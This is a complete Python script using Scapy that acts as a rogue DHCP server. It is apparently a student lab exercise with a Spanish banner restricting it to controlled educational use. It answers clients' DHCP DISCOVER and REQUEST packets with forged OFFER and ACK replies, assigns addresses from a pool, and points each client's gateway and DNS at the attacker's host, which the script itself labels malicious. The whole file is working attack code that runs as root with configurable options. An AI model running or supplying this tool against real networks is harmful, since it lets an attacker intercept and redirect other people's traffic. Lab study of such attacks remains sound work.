#!/usr/bin/env python3
"""
DHCP Spoofing Attack - Matricula 2025-0719
"""
import os
import sys
import time
import signal
import argparse
import ipaddress
import threading

from scapy.all import Ether, IP, UDP, BOOTP, DHCP, sniff, sendp, conf, get_if_hwaddr

RED    = "\033[91m"
GREEN  = "\033[92m"
YELLOW = "\033[93m"
CYAN   = "\033[96m"
RESET  = "\033[0m"
BOLD   = "\033[1m"

BANNER = f"""
{RED}{BOLD}
╔══════════════════════════════════════════════════════════════╗
║       DHCP SPOOFING (Rogue DHCP) - Matricula: 2025-0719      ║
║        SOLO PARA USO EDUCATIVO EN LABORATORIO CONTROLADO     ║
╚══════════════════════════════════════════════════════════════╝
{RESET}"""

lease_table  = {}
pool_lock    = threading.Lock()
active       = True
leases_count = 0
IFACE        = None
SERVER_IP    = None
GATEWAY_IP   = None
DNS_IP       = None
SUBNET       = None
LEASE_TIME   = None
POOL         = []


def signal_handler(sig, frame):
    global active
    active = False
    print(f"\n{YELLOW}[!] Deteniendo servidor DHCP falso...{RESET}")
    print(f"{GREEN}[+] Total leases otorgados: {leases_count}{RESET}")
    sys.exit(0)


def ip_range(start_ip, end_ip):
    start = int(ipaddress.ip_address(start_ip))
    end   = int(ipaddress.ip_address(end_ip))
    return [str(ipaddress.ip_address(ip)) for ip in range(start, end + 1)]


def get_available_ip(mac):
    with pool_lock:
        if mac in lease_table:
            return lease_table[mac]
        assigned = set(lease_table.values())
        for ip in POOL:
            if ip not in assigned:
                lease_table[mac] = ip
                return ip
    return None


def send_offer(pkt, offered_ip):
    server_mac = get_if_hwaddr(IFACE)
    offer = (
        Ether(src=server_mac, dst="ff:ff:ff:ff:ff:ff")
        / IP(src=SERVER_IP, dst="255.255.255.255")
        / UDP(sport=67, dport=68)
        / BOOTP(
            op    = 2,
            yiaddr= offered_ip,
            siaddr= SERVER_IP,
            chaddr= pkt[BOOTP].chaddr,
            xid   = pkt[BOOTP].xid
        )
        / DHCP(options=[
            ("message-type", "offer"),
            ("server_id",    SERVER_IP),
            ("lease_time",   LEASE_TIME),
            ("subnet_mask",  SUBNET),
            ("router",       GATEWAY_IP),
            ("name_server",  DNS_IP),
            "end"
        ])
    )
    sendp(offer, iface=IFACE, verbose=False)


def send_ack(pkt, offered_ip):
    global leases_count
    server_mac = get_if_hwaddr(IFACE)
    ack = (
        Ether(src=server_mac, dst="ff:ff:ff:ff:ff:ff")
        / IP(src=SERVER_IP, dst="255.255.255.255")
        / UDP(sport=67, dport=68)
        / BOOTP(
            op    = 2,
            yiaddr= offered_ip,
            siaddr= SERVER_IP,
            chaddr= pkt[BOOTP].chaddr,
            xid   = pkt[BOOTP].xid
        )
        / DHCP(options=[
            ("message-type", "ack"),
            ("server_id",    SERVER_IP),
            ("lease_time",   LEASE_TIME),
            ("subnet_mask",  SUBNET),
            ("router",       GATEWAY_IP),
            ("name_server",  DNS_IP),
            "end"
        ])
    )
    sendp(ack, iface=IFACE, verbose=False)
    leases_count += 1


def handle_dhcp(pkt):
    if not (DHCP in pkt and BOOTP in pkt):
        return

    dhcp_type  = None
    for opt in pkt[DHCP].options:
        if isinstance(opt, tuple) and opt[0] == "message-type":
            dhcp_type = opt[1]
            break

    client_mac = pkt[Ether].src

    if dhcp_type == 1:  # DISCOVER
        offered_ip = get_available_ip(client_mac)
        if not offered_ip:
            print(f"{RED}[!] Pool de IPs agotado{RESET}")
            return
        print(f"\n{CYAN}[DISCOVER]{RESET} Cliente: {client_mac}")
        print(f"  {GREEN}[OFFER]  {RESET} IP: {offered_ip} | GW: {GATEWAY_IP} | DNS: {DNS_IP}")
        send_offer(pkt, offered_ip)

    elif dhcp_type == 3:  # REQUEST
        offered_ip = get_available_ip(client_mac)
        if not offered_ip:
            return
        print(f"\n{CYAN}[REQUEST]{RESET} Cliente: {client_mac}")
        print(f"  {GREEN}[ACK]    {RESET} IP: {offered_ip} | GW: {GATEWAY_IP} | DNS: {DNS_IP}")
        send_ack(pkt, offered_ip)
        print(f"  {YELLOW}[LEASE #{leases_count}]{RESET} {client_mac} -> {offered_ip}")


def run_attack(iface, pool_start, pool_end, server_ip,
               gateway_ip, dns_ip, subnet, lease_time):
    global IFACE, SERVER_IP, GATEWAY_IP, DNS_IP, SUBNET, LEASE_TIME, POOL

    IFACE      = iface
    SERVER_IP  = server_ip
    GATEWAY_IP = gateway_ip
    DNS_IP     = dns_ip
    SUBNET     = subnet
    LEASE_TIME = lease_time
    POOL       = ip_range(pool_start, pool_end)

    print(f"{GREEN}[+] Servidor DHCP falso:{RESET}")
    print(f"    Interfaz  : {iface}")
    print(f"    Server IP : {server_ip}")
    print(f"    Pool      : {pool_start} - {pool_end} ({len(POOL)} IPs)")
    print(f"    Gateway   : {gateway_ip}  (MALICIOSO)")
    print(f"    DNS       : {dns_ip}  (MALICIOSO)")
    print(f"\n{YELLOW}[*] Escuchando solicitudes DHCP... (Ctrl+C para detener){RESET}\n")

    conf.verb = 0
    sniff(
        iface  = iface,
        filter = "udp and (port 67 or port 68)",
        prn    = handle_dhcp,
        store  = False
    )


def parse_args():
    parser = argparse.ArgumentParser(description="DHCP Spoofing - Matricula 2025-0719")
    parser.add_argument("-i", "--iface",      required=True,           help="Interfaz (ej: eth1)")
    parser.add_argument("--pool-start",       default="20.25.7.50",    help="Inicio pool DHCP")
    parser.add_argument("--pool-end",         default="20.25.7.80",    help="Fin pool DHCP")
    parser.add_argument("--server-ip",        default="20.25.7.100",   help="IP servidor falso")
    parser.add_argument("--gateway",          default="20.25.7.100",   help="Gateway malicioso")
    parser.add_argument("--dns",              default="20.25.7.100",   help="DNS malicioso")
    parser.add_argument("--subnet",           default="255.255.255.0", help="Mascara de subred")
    parser.add_argument("--lease-time",       type=int, default=3600,  help="Lease time segundos")
    return parser.parse_args()


if __name__ == "__main__":
    print(BANNER)
    signal.signal(signal.SIGINT, signal_handler)

    if os.geteuid() != 0:
        print(f"{RED}[!] Requiere root: sudo python3 {sys.argv[0]}{RESET}")
        sys.exit(1)

    args = parse_args()
    run_attack(args.iface, args.pool_start, args.pool_end,
               args.server_ip, args.gateway, args.dns,
               args.subnet, args.lease_time)
